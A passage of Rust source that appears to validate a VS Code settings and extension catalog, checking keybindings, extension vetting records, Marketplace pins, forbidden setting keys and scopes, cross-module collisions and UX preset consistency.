                                "experimental setting '{key}' carried by pack '{pack_id}' is not listed under experimentalSettings['{key}'].packs"
                            ),
                        ));
                    }
                }
            }
        }
    }
}

/// Validates declarative `keybindings.profile` entries declared across all packs in `catalog`.
///
/// Enforces:
/// 1. Every toolchain pack binding MUST restrict its `when` clause to that toolchain's language
///    (for example `editorLangId == rust` or `resourceExtname == .rs` for `rust`).
/// 2. Unbinding entries (`command` starting with `'-'`) MUST declare explicit `remove: true`.
/// 3. Non-removal pack bindings MUST NOT target a command already bound by a locked extension
///    manifest contributed by that pack (checked via `catalog.settings_inventory`).
pub fn validate_pack_keybindings(
    catalog: &WorkspaceCatalog,
    violations: &mut Vec<PolicyViolation>,
) {
    for (pack_id, entries) in &catalog.pack_keybindings {
        if entries.is_empty() {
            continue;
        }
        let Some(def) = catalog.modules.get(pack_id) else {
            continue;
        };
        let src = format!("packs/{pack_id}.jsonc");
        let is_toolchain = def.manifest.kind == crate::model::ModuleKind::Toolchain;

        // Collect all commands already bound by locked extension manifests contributed by this pack.
        let mut manifest_bound_cmds: BTreeMap<String, String> = BTreeMap::new();
        if let Some(inv) = &catalog.settings_inventory {
            for ext_id in def
                .manifest
                .extensions
                .workspace
                .iter()
                .chain(def.manifest.extensions.profile.iter())
            {
                let lc = ext_id.to_ascii_lowercase();
                if let Some(ext_rec) = inv.extensions.get(&lc) {
                    for cmd in &ext_rec.keybinding_commands {
                        manifest_bound_cmds
                            .entry(cmd.clone())
                            .or_insert_with(|| format!("{lc}@{}", ext_rec.version));
                    }
                    for kb in &ext_rec.keybindings {
                        manifest_bound_cmds
                            .entry(kb.command.clone())
                            .or_insert_with(|| format!("{lc}@{}", ext_rec.version));
                    }
                }
            }
        }

        for (idx, entry) in entries.iter().enumerate() {
            let field = format!("keybindings.profile[{idx}]");
            let cmd = entry.command.trim();
            if cmd.starts_with('-') && !entry.remove {
                violations.push(PolicyViolation::with_details(
                    &src,
                    &field,
                    ValidationCode::PolicyViolation,
                    format!(
                        "pack '{pack_id}' keybinding '{cmd}' unbinds a command without explicit \"remove\": true"
                    ),
                ));
            }
            if is_toolchain {
                let when = entry.when.as_deref().unwrap_or("");
                if !crate::keybindings::validate_toolchain_when_scope(pack_id, when) {
                    violations.push(PolicyViolation::with_details(
                        &src,
                        &field,
                        ValidationCode::PolicyViolation,
                        format!(
                            "toolchain pack '{pack_id}' keybinding '{}' ({}) lacks a language-scoped 'when' clause (got {:?})",
                            entry.command, entry.key, when
                        ),
                    ));
                }
            }
            if !entry.remove && !cmd.starts_with('-') {
                if let Some(ext_label) = manifest_bound_cmds.get(cmd) {
                    violations.push(PolicyViolation::with_details(
                        &src,
                        &field,
                        ValidationCode::PolicyViolation,
                        format!(
                            "pack '{pack_id}' keybinding '{cmd}' ({}) binds a command already bound by locked extension manifest '{ext_label}'",
                            entry.key
                        ),
                    ));
                }
            }
        }
    }
}

fn validate_tree_syntax(
    root: &Path,
    dir: &Path,
    checked: &mut usize,
    violations: &mut Vec<PolicyViolation>,
) {
    let Ok(entries) = fs::read_dir(dir) else {
        return;
    };
    let mut paths: Vec<_> = entries.filter_map(Result::ok).map(|e| e.path()).collect();
    paths.sort();

    for path in paths {
        if path.is_symlink() {
            if !path.exists() {
                violations.push(PolicyViolation::with_code(
                    path.display().to_string(),
                    ValidationCode::UnsafePath,
                    "broken symlink",
                ));
            }
            continue;
        }
        if path.is_dir() {
            validate_tree_syntax(root, &path, checked, violations);
            continue;
        }
        let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
            continue;
        };
        if name.ends_with(".jsonc") {
            *checked += 1;
            if let Err(err) = parse_jsonc_settings_object(&path) {
                violations.push(PolicyViolation::with_code(
                    path.display().to_string(),
                    ValidationCode::SyntaxError,
                    err.to_string(),
                ));
            }
        } else if name.ends_with(".json") || name.ends_with(".code-profile") {
            *checked += 1;
            let expect_array =
                name == "extensions.json" && path != root.join("catalog/extensions.json");
            if let Err(err) = read_strict_json_value(&path, expect_array) {
                violations.push(PolicyViolation::with_code(
                    path.display().to_string(),
                    ValidationCode::SyntaxError,
                    err.to_string(),
                ));
            }
        }
    }
}

fn validate_catalog_and_publishers(
    catalog: &WorkspaceCatalog,
    violations: &mut Vec<PolicyViolation>,
    warnings: &mut Vec<PolicyViolation>,
) {
    let is_v2 = catalog.is_v2_layout();
    let ext_src = if is_v2 {
        "catalog/extensions.jsonc"
    } else {
        "catalog/extensions.json"
    };
    let pub_src = if is_v2 {
        "catalog/extensions.jsonc"
    } else {
        "catalog/publishers.json"
    };
    let group_order = catalog.effective_group_order();
    let vetting_enforced = catalog
        .extensions
        .extensions
        .values()
        .any(|rec| rec.vetting.is_some());
    for (k, rec) in &catalog.extensions.extensions {
        if k != &k.to_ascii_lowercase() {
            violations.push(PolicyViolation::with_details(
                ext_src,
                format!("extensions.{k}"),
                ValidationCode::InvalidIdentifier,
                format!("non-lowercase catalog key: {k}"),
            ));
        }
        let prefix = k.split('.').next().unwrap_or("");
        if rec.publisher != prefix {
            violations.push(PolicyViolation::with_details(
                ext_src,
                format!("extensions.{k}.publisher"),
                ValidationCode::CrossFieldConflict,
                format!(
                    "publisher prefix mismatch for {k}: publisher={} expected={prefix}",
                    rec.publisher
                ),
            ));
        }
        if !rec.has_valid_compromise_advisory() {
            violations.push(PolicyViolation::with_details(
                ext_src,
                format!("extensions.{k}.advisory"),
                ValidationCode::MissingRequired,
                format!(
                    "compromised extension record '{k}' must cite a non-empty primary advisory reference"
                ),
            ));
        } else if rec
            .impersonates
            .as_deref()
            .is_some_and(|imp| !imp.trim().is_empty())
            && rec
                .advisory
                .as_deref()
                .is_none_or(|adv| adv.trim().is_empty())
        {
            violations.push(PolicyViolation::with_details(
                ext_src,
                format!("extensions.{k}.advisory"),
                ValidationCode::MissingRequired,
                format!(
                    "impersonator extension record '{k}' must cite a non-empty primary advisory reference"
                ),
            ));
        }
        if let Some(ref builtin) = rec.superseded_by_builtin {
            if builtin.feature.trim().is_empty() || builtin.since_version.trim().is_empty() {
                violations.push(PolicyViolation::with_details(
                    ext_src,
                    format!("extensions.{k}.supersededByBuiltin"),
                    ValidationCode::MissingRequired,
                    format!(
                        "supersededByBuiltin record for '{k}' must declare non-empty feature and sinceVersion"
                    ),
                ));
            }
        }
        if let Some(ref vetting) = rec.vetting {
            if !vetting.publisher.eq_ignore_ascii_case(&rec.publisher) {
                violations.push(PolicyViolation::with_details(
                    ext_src,
                    format!("extensions.{k}.vetting.publisher"),
                    ValidationCode::CrossFieldConflict,
                    format!(
                        "vetting record publisher '{}' does not match extension publisher '{}' for '{k}'",
                        vetting.publisher, rec.publisher
                    ),
                ));
            }
            if vetting
                .license
                .as_deref()
                .is_none_or(|lic| lic.trim().is_empty())
            {
                violations.push(PolicyViolation::with_details(
                    ext_src,
                    format!("extensions.{k}.vetting.license"),
                    ValidationCode::MissingRequired,
                    format!("vetting record for '{k}' must declare a non-empty license"),
                ));
            }
            if !matches!(
                vetting.maintenance_status.as_str(),
                "active" | "maintained" | "low-activity" | "archived"
            ) {
                violations.push(PolicyViolation::with_details(
                    ext_src,
                    format!("extensions.{k}.vetting.maintenanceStatus"),
                    ValidationCode::ValueConstraint,
                    format!(
                        "vetting record for '{k}' has invalid maintenanceStatus '{}' (expected active, maintained, low-activity, or archived)",
                        vetting.maintenance_status
                    ),
                ));
            }
            if vetting.registries.is_empty()
                || vetting
                    .registries
                    .iter()
                    .any(|reg| !matches!(reg.as_str(), "marketplace" | "open-vsx"))
            {
                violations.push(PolicyViolation::with_details(
                    ext_src,
                    format!("extensions.{k}.vetting.registries"),
                    ValidationCode::ValueConstraint,
                    format!(
                        "vetting record for '{k}' must list at least one valid registry ('marketplace' or 'open-vsx')"
                    ),
                ));
            }
        }
        if let ExtensionLifecycle::Superseded { replaced_by } = rec.lifecycle() {
            if !rec.is_superseded_by_builtin() {
                let valid_replacement = replaced_by
                    .as_deref()
                    .and_then(|r| catalog.extensions.extensions.get(r))
                    .is_some_and(|target| target.status == ExtensionStatus::Active);
                if !valid_replacement {
                    violations.push(PolicyViolation::with_details(
                        ext_src,
                        format!("extensions.{k}.replacedBy"),
                        ValidationCode::CrossFieldConflict,
                        format!("superseded {k} missing active replacedBy"),
                    ));
                }
            }
        }
        if rec.status == ExtensionStatus::Active
            && !group_order
                .iter()
                .any(|g| g.eq_ignore_ascii_case(&rec.group))
        {
            violations.push(PolicyViolation::with_details(
                ext_src,
                format!("extensions.{k}.group"),
                ValidationCode::ValueConstraint,
                format!("catalog group '{}' is missing from GROUP_ORDER", rec.group),
            ));
        }
    }

    let mut active_mod_ids: BTreeSet<String> = BTreeSet::new();
    let mut unwanted_mod_ids: BTreeSet<String> = BTreeSet::new();
    for def in catalog.modules.values() {
        for id in def
            .manifest
            .extensions
            .workspace
            .iter()
            .chain(def.manifest.extensions.profile.iter())
        {
            active_mod_ids.insert(id.to_ascii_lowercase());
        }
        for id in &def.manifest.extensions.unwanted {
            unwanted_mod_ids.insert(id.to_ascii_lowercase());
        }
    }

    let mut unvetted_active_count = 0usize;
    for id in &active_mod_ids {
        match catalog.extensions.extensions.get(id) {
            Some(rec) => {
                if rec.status != ExtensionStatus::Active {
                    violations.push(PolicyViolation::with_details(
                        ext_src,
                        format!("extensions.{id}"),
                        ValidationCode::MissingRequired,
                        format!("module extension not active in catalog: {id}"),
                    ));
                }
                if let Some(ref builtin) = rec.superseded_by_builtin {
                    violations.push(PolicyViolation::with_details(
                        ext_src,
                        format!("extensions.{id}.supersededByBuiltin"),
                        ValidationCode::PolicyViolation,
                        format!(
                            "pack extension '{id}' is superseded by built-in VS Code feature '{}' (since VS Code {}) and must not be included in active packs",
                            builtin.feature, builtin.since_version
                        ),
                    ));
                }
                if rec.vetting.is_none() {
                    if vetting_enforced {
                        violations.push(PolicyViolation::with_details(
                            ext_src,
                            format!("extensions.{id}.vetting"),
                            ValidationCode::MissingRequired,
                            format!(
                                "pack extension '{id}' is missing a required vetting record in {ext_src}"
                            ),
                        ));
                    } else {
                        unvetted_active_count += 1;
                    }
                }
            }
            None => {
                violations.push(PolicyViolation::with_details(
                    ext_src,
                    format!("extensions.{id}"),
                    ValidationCode::MissingRequired,
                    format!("module extension not active in catalog: {id}"),
                ));
            }
        }
    }
    if unvetted_active_count > 0 {
        warnings.push(PolicyViolation::with_details(
            ext_src,
            "extensions",
            ValidationCode::PolicyViolation,
            format!(
                "v3.1.0 vetting migration grace: {unvetted_active_count} active pack extension(s) in {ext_src} lack vetting records; populate vetting records before v3.2.0"
            ),
        ));
    }
    for (k, rec) in &catalog.extensions.extensions {
        if rec.status == ExtensionStatus::Active && !active_mod_ids.contains(k) {
            violations.push(PolicyViolation::with_details(
                ext_src,
                format!("extensions.{k}"),
                ValidationCode::PolicyViolation,
                format!("orphan active catalog entry unreferenced by any module: {k}"),
            ));
        }
    }
    for id in &unwanted_mod_ids {
        if !catalog.extensions.extensions.contains_key(id) {
            violations.push(PolicyViolation::with_details(
                ext_src,
                format!("extensions.{id}"),
                ValidationCode::MissingRequired,
                format!("module unwanted extension missing from catalog: {id}"),
            ));
        }
    }

    // Exact LC_ALL=C sorted unique lowercase active module publishers.
    let expected_pubs: Vec<String> = active_mod_ids
        .iter()
        .map(|id| id.split('.').next().unwrap_or("").to_string())
        .collect::<BTreeSet<_>>()
        .into_iter()
        .collect();
    let actual_pubs = &catalog.publishers.publishers;
    let mut normalized_actual: Vec<String> = actual_pubs
        .iter()
        .map(|p| p.to_ascii_lowercase())
        .collect::<BTreeSet<_>>()
        .into_iter()
        .collect();
    normalized_actual.sort();
    if actual_pubs != &normalized_actual {
        violations.push(PolicyViolation::with_code(
            pub_src,
            ValidationCode::PolicyViolation,
            format!("{pub_src} publishers are not strictly lowercase, unique, and LC_ALL=C sorted"),
        ));
    }
    if normalized_actual != expected_pubs {
        violations.push(PolicyViolation::with_code(
            pub_src,
            ValidationCode::PolicyViolation,
            format!("{pub_src} drifted from active module publishers"),
        ));
    }
}

fn validate_pins(catalog: &WorkspaceCatalog, violations: &mut Vec<PolicyViolation>) {
    let is_v2 = catalog.is_v2_layout();
    let pins_label = if is_v2 {
        "vsp.lock.json"
    } else {
        "catalog/extension-pins.json"
    };

    match &catalog.pins {
        PinsLoadState::Missing(path) => {
            violations.push(PolicyViolation::with_code(
                path.display().to_string(),
                ValidationCode::MissingRequired,
                format!("{pins_label} is missing or unreadable"),
            ));
        }
        PinsLoadState::Invalid { path, error } => {
            violations.push(PolicyViolation::with_code(
                path.display().to_string(),
                ValidationCode::SchemaType,
                format!("{pins_label} parse failed: {error}"),
            ));
        }
        PinsLoadState::Loaded(manifest) => {
            for (k, pin) in &manifest.pins {
                if k != &k.to_ascii_lowercase() {
                    violations.push(PolicyViolation::with_details(
                        pins_label,
                        format!("pins.{k}"),
                        ValidationCode::InvalidIdentifier,
                        format!("non-lowercase pin key: {k}"),
                    ));
                }
                if pin.sha256.is_none() {
                    violations.push(PolicyViolation::with_details(
                        pins_label,
                        format!("pins.{k}.sha256"),
                        ValidationCode::InvalidFormat,
                        format!("invalid sha256 for pin {k}"),
                    ));
                }
                if !pin
                    .vsix_url
                    .as_ref()
                    .is_some_and(crate::model::PinVsixUrl::is_marketplace)
                {
                    let redacted = redact_url_userinfo(pin.vsix_url_str());
                    violations.push(PolicyViolation::with_details(
                        pins_label,
                        format!("pins.{k}.vsix_url"),
                        ValidationCode::UnsafeUrl,
                        format!("invalid or non-Marketplace vsix_url for pin {k}: {redacted}"),
                    ));
                }
            }
        }
    }
}

fn validate_settings_fragment(
    catalog: &WorkspaceCatalog,
    source: &str,
    map: &Map<String, Value>,
    is_workspace: bool,
    ux_keys: &[String],
    violations: &mut Vec<PolicyViolation>,
    warnings: &mut Vec<PolicyViolation>,
) {
    let autonomy_policy = catalog.policy.as_ref().map(|p| &p.autonomy_deny_list);
    check_autonomy_map_with_policy(map, &[], source, autonomy_policy, violations, warnings);
    check_shipped_pack_value_and_policy_lints(catalog, source, map, violations);

    if is_workspace {
        if map.contains_key("editor.defaultFormatter") {
            violations.push(PolicyViolation::with_details(
                source,
                "editor.defaultFormatter",
                ValidationCode::PolicyViolation,
                "top-level editor.defaultFormatter forbidden in workspace settings (scope inside [lang])",
            ));
        }
        for flat in flatten_setting_paths(map) {
            let k = &flat.key;
            if ux_keys.iter().any(|u| u == k) {
                violations.push(PolicyViolation::with_details(
                    source,
                    k.as_str(),
                    ValidationCode::PolicyViolation,
                    format!("personal UX key forbidden in workspace settings: {k}"),
                ));
            }
        }
        if let Some(Value::Object(we)) = map.get("files.watcherExclude") {
            for k in we.keys() {
                if !k.ends_with("/**") {
                    violations.push(PolicyViolation::with_details(
                        source,
                        format!("files.watcherExclude.{k}"),
                        ValidationCode::PolicyViolation,
                        format!("files.watcherExclude missing trailing /** : {k}"),
                    ));
                }
            }
        }
        let serialized = Value::Object(map.clone()).to_string();
        for bad in [
            "/opt/homebrew/",
            "/usr/local/opt/",
            "/Users/",
            "${command:jenv.javaHome}",
        ] {
            if serialized.contains(bad) {
                violations.push(PolicyViolation::with_code(
                    source,
                    ValidationCode::PolicyViolation,
                    format!("hardcoded host path or broken jenv command found ({bad})"),
                ));
            }
        }
    }

    if catalog.policy.is_none() && catalog.setting_scopes.is_none() {
        return;
    }

    let vscode_version = catalog
        .policy
        .as_ref()
        .map(|p| p.vscode_version.as_str())
        .or_else(|| {
            catalog
                .setting_scopes
                .as_ref()
                .map(|s| s.vscode_version.as_str())
        })
        .unwrap_or("");

    let mut forbidden_keys: BTreeSet<&str> = BTreeSet::new();
    if let Some(pol) = &catalog.policy {
        forbidden_keys.extend(pol.forbidden_keys.iter().map(String::as_str));
    }
    if let Some(scopes) = &catalog.setting_scopes {
        forbidden_keys.extend(scopes.forbidden_keys.iter().map(String::as_str));
    }

    let ws_fragment_label = if catalog.is_v2_layout() {
        "settings.workspace"
    } else {
        "settings.workspace.jsonc"
    };

    // Nested objects and `[language]` blocks are flattened to dotted keys first, so a nested
    // form cannot avoid the forbidden-key and scope lints.
    for flat in flatten_setting_paths(map) {
        let key = &flat.key;
        let value = flat.value;
        if forbidden_keys.contains(key.as_str()) {
            violations.push(PolicyViolation::with_details(
                source,
                key.as_str(),
                ValidationCode::PolicyViolation,
                format!("forbidden/deprecated VS Code {vscode_version} key: {key}"),
            ));
        }
        let spec = catalog
            .policy
            .as_ref()
            .and_then(|p| p.scopes.get(key))
            .or_else(|| {
                catalog
                    .setting_scopes
                    .as_ref()
                    .and_then(|s| s.settings.get(key))
            });
        let Some(spec) = spec else {
            continue;
        };

        // A `[language]` block in a workspace file is the intended place for a
        // language-specific override of a profile-layer editor setting (for example
        // `"[markdown]": {"editor.quickSuggestions": ..}`), so the `profile` scope is not
        // reported there. `machine` and `application` settings are reported in every form.
        let scope_forbidden_here = if flat.in_language_block {
            matches!(
                spec.scope,
                SettingScope::Machine | SettingScope::Application
            )
        } else {
            matches!(
                spec.scope,
                SettingScope::Machine | SettingScope::Profile | SettingScope::Application
            )
        };
        if is_workspace && scope_forbidden_here {
            violations.push(PolicyViolation::with_details(
                source,
                key.as_str(),
                ValidationCode::PolicyViolation,
                format!(
                    "key {key} has scope={} and is forbidden in {ws_fragment_label}",
                    spec.scope
                ),
            ));
        } else if spec.scope == SettingScope::Application
            && spec.allow_in_compiled_profile == Some(false)
        {
            violations.push(PolicyViolation::with_details(
                source,
                key.as_str(),
                ValidationCode::PolicyViolation,
                format!("key {key} is application-scoped and disallowed in compiled modules"),
            ));
        }

        let actual_type = json_type_name(value);
        if spec.value_type == JsonValueType::Integer {
            if !is_json_integer_value(value) {
                violations.push(PolicyViolation::with_details(
                    source,
                    key.as_str(),
                    ValidationCode::SchemaType,
                    format!("key {key} expected integer, got {actual_type}"),
                ));
            }
        } else if !(spec.value_type.matches_value(value)
            || spec.allow_boolean && value.is_boolean())
        {
            violations.push(PolicyViolation::with_details(
                source,
                key.as_str(),
                ValidationCode::SchemaType,
                format!("key {key} expected {}, got {actual_type}", spec.value_type),
            ));
        }

        if let (Some(allowed), Some(s)) = (&spec.allowed_enum, value.as_str()) {
            if !allowed.iter().any(|a| a == s) {
                violations.push(PolicyViolation::with_details(
                    source,
                    key.as_str(),
                    ValidationCode::ValueConstraint,
                    format!("key {key} value \"{s}\" not in allowed enum {allowed:?}"),
                ));
            }
        }

        if spec.nested_value_type == Some(JsonValueType::Integer) {
            if let Value::Object(obj) = value {
                for (sub_k, sub_v) in obj {
                    if !is_json_integer_value(sub_v) {
                        violations.push(PolicyViolation::with_details(
                            source,
                            format!("{key}.{sub_k}"),
                            ValidationCode::SchemaType,
                            format!("key {key}.{sub_k} must be integer"),
                        ));
                    }
                }
            }
        }
    }
}

type BorrowedScalarLeafMap<'a> = BTreeMap<Vec<&'a str>, &'a Value>;
type BorrowedObjectPathSet<'a> = BTreeSet<Vec<&'a str>>;

struct PrecomputedModuleSettings<'a> {
    ws: Option<(BorrowedScalarLeafMap<'a>, BorrowedObjectPathSet<'a>)>,
    pr: Option<(BorrowedScalarLeafMap<'a>, BorrowedObjectPathSet<'a>)>,
}

fn validate_module_collisions(catalog: &WorkspaceCatalog, violations: &mut Vec<PolicyViolation>) {
    // Precompute transitive requires[] ancestors for each module using borrowed &str keys.
    let mut ancestors: BTreeMap<&str, BTreeSet<&str>> = BTreeMap::new();
    for id in catalog.modules.keys() {
        let mut seen: BTreeSet<&str> = BTreeSet::new();
        let mut stack: Vec<&str> = vec![id.as_str()];
        while let Some(cur) = stack.pop() {
            if let Some(def) = catalog.modules.get(cur) {
                for req in &def.manifest.requires {
                    if seen.insert(req.as_str()) {
                        stack.push(req.as_str());
                    }
                }
            }
        }
        ancestors.insert(id.as_str(), seen);
    }

    // Precompute borrowed scalar leaf maps and object-path sets ONCE per module & scope
    // before the O(N^2) pair comparison loop (zero Value/String cloning per pair).
    let mods: Vec<&ModuleDefinition> = catalog.modules.values().collect();
    let precomputed: Vec<PrecomputedModuleSettings<'_>> = mods
        .iter()
        .map(|def| PrecomputedModuleSettings {
            ws: def
                .workspace_settings
                .as_ref()
                .map(|m| (collect_scalar_leaves(m), collect_object_paths(m))),
            pr: def
                .profile_settings
                .as_ref()
                .map(|m| (collect_scalar_leaves(m), collect_object_paths(m))),
        })
        .collect();

    for i in 0..mods.len() {
        for j in (i + 1)..mods.len() {
            let a = mods[i];
            let b = mods[j];

            if a.manifest.kind == ModuleKind::Ux && b.manifest.kind == ModuleKind::Ux {
                continue;
            }
            if a.manifest.conflicts.iter().any(|c| c == &b.manifest.id)
                || b.manifest.conflicts.iter().any(|c| c == &a.manifest.id)
            {
                continue;
            }
            if ancestors
                .get(a.manifest.id.as_str())
                .is_some_and(|set| set.contains(b.manifest.id.as_str()))
                || ancestors
                    .get(b.manifest.id.as_str())
                    .is_some_and(|set| set.contains(a.manifest.id.as_str()))
            {
                continue;
            }

            for (scope_label, scope_a, scope_b) in [
                ("ws", &precomputed[i].ws, &precomputed[j].ws),
                ("pr", &precomputed[i].pr, &precomputed[j].pr),
            ] {
                let (Some((la, oa)), Some((lb, ob))) = (scope_a, scope_b) else {
                    continue;
                };

                for (path_a, val_a) in la {
                    let joined_a = path_a.join(".");
                    if let Some(val_b) = lb.get(path_a) {
                        if val_a != val_b || json_type_name(val_a) != json_type_name(val_b) {
                            violations.push(PolicyViolation::with_details(
                                format!("{}/{}", a.manifest.id, b.manifest.id),
                                joined_a.clone(),
                                ValidationCode::CrossFieldConflict,
                                format!(
                                    "sibling collision ({scope_label}) between {} and {} at {joined_a}: {val_a} vs {val_b}",
                                    a.manifest.id, b.manifest.id,
                                ),
                            ));
                        }
                    }
                    if ob.contains(path_a) {
                        violations.push(PolicyViolation::with_details(
                            format!("{}/{}", a.manifest.id, b.manifest.id),
                            joined_a.clone(),
                            ValidationCode::CrossFieldConflict,
                            format!(
                                "object-vs-leaf collision ({scope_label}) between {} (leaf) and {} (object) at {joined_a}",
                                a.manifest.id, b.manifest.id,
                            ),
                        ));
                    }
                }
                for path_b in lb.keys() {
                    if oa.contains(path_b) {
                        let joined_b = path_b.join(".");
                        violations.push(PolicyViolation::with_details(
                            format!("{}/{}", a.manifest.id, b.manifest.id),
                            joined_b.clone(),
                            ValidationCode::CrossFieldConflict,
                            format!(
                                "object-vs-leaf collision ({scope_label}) between {} (object) and {} (leaf) at {joined_b}",
                                a.manifest.id, b.manifest.id,
                            ),
                        ));
                    }
                }
            }
        }
    }
}

fn validate_ux_symmetry(catalog: &WorkspaceCatalog, violations: &mut Vec<PolicyViolation>) {
    let is_v2 = catalog.is_v2_layout();
    let ux_group_src = if is_v2 { "packs (ux)" } else { "modules/ux" };
    let default_src = if is_v2 {
        "packs/default (virtual)"
    } else {
        "modules/ux/default/settings.profile.jsonc"
    };
    let crisp_src = if is_v2 {
        "packs/crisp.jsonc"
    } else {
        "modules/ux/crisp/settings.profile.jsonc"
    };
    let retina_src = if is_v2 {
        "packs/retina.jsonc"
    } else {
        "modules/ux/retina/settings.profile.jsonc"
    };

    let (Some(crisp), Some(retina), Some(default_ux), Some(core)) = (
        catalog
            .modules
            .get("crisp")
            .and_then(|m| m.profile_settings.as_ref()),
        catalog
            .modules
            .get("retina")
            .and_then(|m| m.profile_settings.as_ref()),
        catalog
            .modules
            .get("default")
            .and_then(|m| m.profile_settings.as_ref()),
        catalog
            .modules
            .get("core-editor")
            .and_then(|m| m.profile_settings.as_ref()),
    ) else {
        violations.push(PolicyViolation::with_code(
            ux_group_src,
            ValidationCode::MissingRequired,
            "missing required UX or core-editor settings fragments (crisp, retina, default, core-editor)",
        ));
        return;
    };

    let expected_ux_owned = catalog.expected_ux_keys();
    let expected_ux: Vec<&str> = expected_ux_owned.iter().map(String::as_str).collect();
    let crisp_keys: Vec<&str> = crisp.keys().map(String::as_str).collect();
    let retina_keys: Vec<&str> = retina.keys().map(String::as_str).collect();
    if crisp_keys != retina_keys {
        violations.push(PolicyViolation::with_code(
            ux_group_src,
            ValidationCode::CrossFieldConflict,
            "crisp and retina UX presets have different key sets",
        ));
    }
    if crisp_keys != expected_ux {
        violations.push(PolicyViolation::with_code(
            ux_group_src,
            ValidationCode::CrossFieldConflict,
            format!(
                "UX presets do not match the expected {} symmetric managed keys",
                expected_ux.len()
            ),
        ));
    }
    if !default_ux.is_empty() {
        violations.push(PolicyViolation::with_code(
            default_src,
            ValidationCode::PolicyViolation,
            format!("{default_src} must be empty {{}}"),
        ));
    }
    if retina.get("workbench.iconTheme").and_then(Value::as_str) != Some("catppuccin-mocha") {
        violations.push(PolicyViolation::with_details(
            retina_src,
            "workbench.iconTheme",
            ValidationCode::PolicyViolation,
            "retina workbench.iconTheme must be 'catppuccin-mocha'",
        ));
    }
    if retina
        .get("workbench.productIconTheme")
        .and_then(Value::as_str)
        != Some("fluent-icons")
    {
        violations.push(PolicyViolation::with_details(
            retina_src,
            "workbench.productIconTheme",
            ValidationCode::PolicyViolation,
            "retina workbench.productIconTheme must be 'fluent-icons'",
        ));
    }
    if crisp
        .get("workbench.productIconTheme")
        .and_then(Value::as_str)
        != Some("material-product-icons")
    {
        violations.push(PolicyViolation::with_details(
            crisp_src,
            "workbench.productIconTheme",
            ValidationCode::PolicyViolation,
            "crisp workbench.productIconTheme must be 'material-product-icons'",
        ));
    }
    for k in &crisp_keys {
        if core.contains_key(*k) {
            violations.push(PolicyViolation::with_details(
                ux_group_src,
                *k,
                ValidationCode::CrossFieldConflict,
                format!("key '{k}' appears in both UX preset and core-editor"),
            ));
        }
    }
}

fn validate_profiles_and_artifacts(
    catalog: &WorkspaceCatalog,
    ux_keys: &[String],
    violations: &mut Vec<PolicyViolation>,
    warnings: &mut Vec<PolicyViolation>,
) {
    let is_embedded = catalog.root == Path::new(EMBEDDED_ROOT_LABEL);
    let policy = catalog.policy.as_ref();
    let autonomy_policy = policy.map(|p| &p.autonomy_deny_list);

    for (name, recipe) in &catalog.profiles {
        let src = format!("preset:{name}");
        // Inspect typed ScopedOverrides directly (zero `serde_json::to_value(recipe)` round-trip).
        if !recipe.overrides.workspace.is_empty() {
            let ws_src = format!("{src} (overrides.workspace)");
            validate_settings_fragment(
                catalog,
                &ws_src,
                &recipe.overrides.workspace,
                true,
                ux_keys,
                violations,
                warnings,
            );
        }
        if !recipe.overrides.profile.is_empty() {
            let prof_src = format!("{src} (overrides.profile)");
            validate_settings_fragment(
                catalog,
                &prof_src,
                &recipe.overrides.profile,
                false,
                ux_keys,
                violations,
                warnings,
            );
        }

        // Resolve each profile ONCE when its UX is already default (all canonical presets).
        let compiled_res = if recipe.ux == UxPreset::Default {
            match resolve_profile_recipe(catalog, name, &[], &[], Some(UxPreset::Default), None) {
                Ok(resolved) => {
                    compile_canonical_profile_settings_from_resolved(catalog, recipe, &resolved)
                }
                Err(err) => {
                    violations.push(PolicyViolation::with_code(
                        src,
                        ValidationCode::CrossFieldConflict,
                        format!("profile '{name}' recipe failed resolution: {err}"),
                    ));
                    continue;
                }
            }
        } else {
            if let Err(err) = resolve_profile_recipe(catalog, name, &[], &[], None, None) {
                violations.push(PolicyViolation::with_code(
                    src,
                    ValidationCode::CrossFieldConflict,
                    format!("profile '{name}' recipe failed resolution: {err}"),
                ));
                continue;
            }
            compile_canonical_profile_settings(catalog, name)
        };

        match compiled_res {
            Ok(compiled) => {
                let mut compiled_warnings = Vec::new();
                check_autonomy_map_with_policy(
                    &compiled,
                    &[],
                    &src,
                    autonomy_policy,
                    violations,
                    &mut compiled_warnings,
                );
                check_baseline_invariants_map(&compiled, &src, true, ux_keys, policy, violations);
            }
            Err(err) => {
                violations.push(PolicyViolation::with_code(
                    src,
                    ValidationCode::PolicyViolation,
                    format!("profile '{name}' canonical settings compilation failed: {err}"),
                ));
            }
        }
    }

    if is_embedded {
        return;
    }

    // Forbidden security-bypass paths.
    for bad in ["agents", ".agents/settings.local.json"] {
        if catalog.root.join(bad).exists() {
            violations.push(PolicyViolation::with_code(
                bad,
                ValidationCode::UnsafePath,
                format!("forbidden security-bypass file exists in repo: {bad}"),
            ));
        }
    }

    // Tracked _merged/*.json invariants (if present).
    let merged_dir = catalog.root.join("_merged");
    if merged_dir.is_dir() {
        if let Ok(entries) = fs::read_dir(&merged_dir) {
            let mut files: Vec<_> = entries
                .filter_map(Result::ok)
                .map(|e| e.path())
                .filter(|p| p.extension().is_some_and(|e| e == "json") && p.is_file())
                .collect();
            files.sort();
            for path in files {
                let src = path.display().to_string();
                if let Ok(Value::Object(map)) = read_strict_json_value(&path, false) {
                    let mut artifact_warnings = Vec::new();
                    check_autonomy_map_with_policy(
                        &map,
                        &[],
                        &src,
                        autonomy_policy,
                        violations,
                        &mut artifact_warnings,
                    );
                    check_baseline_invariants_map(&map, &src, false, ux_keys, policy, violations);
                }
            }
        }
    }

    // Tracked exports/*.code-profile and exports/SHA256SUMS (if present).
    let exports_dir = catalog.root.join("exports");
    if exports_dir.is_dir() {
        let mut regular_bundles = BTreeSet::new();
        if let Ok(entries) = fs::read_dir(&exports_dir) {
            let mut files: Vec<_> = entries.filter_map(Result::ok).map(|e| e.path()).collect();
            files.sort();
            for path in files {
                if path.is_symlink() || !path.is_file() {
                    continue;
                }
                if path.extension().is_some_and(|e| e == "code-profile") {
                    if let Some(fname) = path.file_name().and_then(|n| n.to_str()) {
                        regular_bundles.insert(fname.to_string());
                    }
                    let src = path.display().to_string();
                    // Typed CodeProfileBundle deserialization (zero raw `.get("settings")` Value walk).
                    if let Ok(bundle) = read_strict_json::<CodeProfileBundle>(&path) {
                        let mut bundle_warnings = Vec::new();
                        check_autonomy_map_with_policy(
                            &bundle.settings,
                            &[],
                            &src,
                            autonomy_policy,
                            violations,
                            &mut bundle_warnings,
                        );
                        check_baseline_invariants_map(
                            &bundle.settings,
                            &src,
                            true,
